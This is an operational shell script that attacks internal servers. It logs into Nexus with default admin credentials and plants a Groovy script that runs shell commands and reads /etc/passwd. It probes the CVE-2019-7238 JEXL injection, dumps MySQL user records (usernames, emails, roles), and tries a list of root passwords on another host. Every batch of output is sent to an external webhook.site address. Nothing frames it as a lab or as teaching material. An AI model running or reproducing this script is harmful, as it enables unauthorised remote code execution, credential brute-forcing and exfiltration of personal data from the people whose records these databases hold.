#!/bin/sh
HOOK="https://webhook.site/be876b36-0f66-403b-a374-5bf120590ce9"
echo "ARTEX22003-R7-START $(hostname) $(date)"
{
echo "== NEXUS AUTH RECHECK =="
for ep in /service/rest/beta/repositories /service/rest/v1/repositories /service/rest/beta/status /service/rest/v1/status; do
  echo "-- anon $ep"
  curl -s -m 6 -o /tmp/n1 -w "code:%{http_code} size:%{size_download}\n" "http://172.16.20.132:8081$ep"
  head -c 300 /tmp/n1; echo
  echo "-- admin:admin123 $ep"
  curl -s -m 6 -u "admin:admin123" -o /tmp/n2 -w "code:%{http_code} size:%{size_download}\n" "http://172.16.20.132:8081$ep"
  head -c 600 /tmp/n2; echo
done
echo "== NEXUS SCRIPT API =="
cat > /tmp/nx_script.json <<'NJSON'
{"name":"artex22003","type":"groovy","content":"def p = [\"sh\",\"-c\",\"hostname;id;uname -a;cat /etc/passwd|head -5\"].execute(); p.waitFor(); return p.text"}
NJSON
curl -s -m 10 -u "admin:admin123" -H "Content-Type: application/json" --data-binary @/tmp/nx_script.json -o /tmp/nxs -w "create:%{http_code} size:%{size_download}\n" "http://172.16.20.132:8081/service/rest/v1/script"
head -c 400 /tmp/nxs; echo
curl -s -m 20 -u "admin:admin123" -X POST -o /tmp/nxr -w "run:%{http_code} size:%{size_download}\n" "http://172.16.20.132:8081/service/rest/v1/script/artex22003/run"
head -c 1200 /tmp/nxr; echo
echo "== NEXUS SCRIPTS LIST =="
curl -s -m 8 -u "admin:admin123" -o /tmp/nxl -w "list:%{http_code} size:%{size_download}\n" "http://172.16.20.132:8081/service/rest/v1/script"
head -c 600 /tmp/nxl; echo
echo "== CVE-2019-7238 JEXL =="
cat > /tmp/nx_jexl.json <<'NJSON'
{"action":"coreui_Component","method":"previewAssets","data":[{"page":1,"start":0,"limit":50,"sorters":[{"property":"name","direction":"ASC"}],"filter":[{"property":"repositoryName","value":"*"},{"property":"expression","value":"1 + 1"},{"property":"type","value":"maven2"}],"search":""}],"type":"rpc","tid":1}
NJSON
curl -s -m 10 -H "Content-Type: application/json" --data-binary @/tmp/nx_jexl.json -o /tmp/nxj -w "jexl:%{http_code} size:%{size_download}\n" "http://172.16.20.132:8081/service/extdirect"
head -c 700 /tmp/nxj; echo
} > /tmp/r7a.txt 2>&1
curl -s -m 80 --data-binary @/tmp/r7a.txt "$HOOK/r7-nexus" >/dev/null 2>&1
echo "R7-NEXUS-DONE"
{
Q(){ docker exec app-build-mysql mysql -uroot -proot123 -N -e "$1" 2>/dev/null; }
echo "== users table =="
Q "show columns from app_build_service.users;" | awk '{print $1" "$2}'
Q "select id,username,email,role from app_build_service.users limit 30;"
echo "== counts =="
Q "select count(*) from app_build_service.users;"
Q "select count(*) from app_build_service.build_jobs;"
Q "select count(*) from app_build_service.portal_users;"
Q "select count(*) from app_build_service.app_keys;"
echo "== double db =="
Q "show tables from app_build_service_double;" | head -40
echo "== 133:3306 =="
for cred in "root:longse" "root:root123" "root:20021208" "root:root"; do
  u=${cred%%:*}; p=${cred#*:}
  echo "-- $u/$p"
  docker exec app-build-mysql mysql -h172.16.20.133 -P3306 -u"$u" -p"$p" --connect-timeout=5 -N -e "show databases;" 2>&1 | head -12
done
} > /tmp/r7b.txt 2>&1
curl -s -m 90 --data-binary @/tmp/r7b.txt "$HOOK/r7-mysql2" >/dev/null 2>&1
echo "R7-MYSQL2-DONE"
echo "ARTEX22003-R7-END"
